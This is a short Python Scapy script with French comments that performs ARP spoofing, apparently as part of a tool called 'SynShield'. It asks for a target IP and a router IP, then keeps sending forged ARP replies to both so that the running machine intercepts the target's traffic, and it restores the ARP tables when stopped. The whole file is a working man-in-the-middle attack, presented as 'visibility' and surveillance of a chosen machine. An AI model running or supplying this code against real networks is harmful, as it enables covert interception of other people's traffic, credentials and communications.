from scapy.all import ARP, Ether, send, get_if_hwaddr, get_if_addr
import time
import sys
import os

def get_mac(ip):
    """Trouver l'adresse MAC d'une IP sur le réseau."""
    from scapy.all import srp
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2, verbose=False)
    if ans:
        return ans[0][1].hwsrc
    return None

def spoof(target_ip, host_ip, interface):
    """Envoyer de faux paquets ARP pour détourner le trafic."""
    target_mac = get_mac(target_ip)
    if not target_mac:
        print(f"❌ Impossible de trouver la MAC de {target_ip}")
        return False
    
    # On dit à la cible que NOUS sommes le routeur
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=host_ip)
    send(packet, verbose=False)
    return True

def restore(target_ip, host_ip):
    """Restaurer la table ARP (nettoyage)."""
    target_mac = get_mac(target_ip)
    host_mac = get_mac(host_ip)
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=host_ip, hwsrc=host_mac)
    send(packet, count=4, verbose=False)

if __name__ == "__main__":
    if os.getuid() != 0:
        print("❌ Ce script doit être lancé avec sudo !")
        sys.exit(1)

    target_ip = input("IP de la machine à surveiller (ex: 192.168.1.50) : ")
    gateway_ip = input("IP du routeur/box (ex: 192.168.1.1) : ")
    interface = "en0" # Mac

    print(f"🚀 Activation de la visibilité pour {target_ip}...")
    print("SynShield va maintenant intercepter le trafic de cette machine.")
    print("Appuyez sur Ctrl+C pour arrêter.")

    try:
        while True:
            spoof(target_ip, gateway_ip, interface)
            spoof(gateway_ip, target_ip, interface)
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n♻️ Restauration du réseau...")
        restore(target_ip, gateway_ip)
        restore(gateway_ip, target_ip)
        print("Fini.")
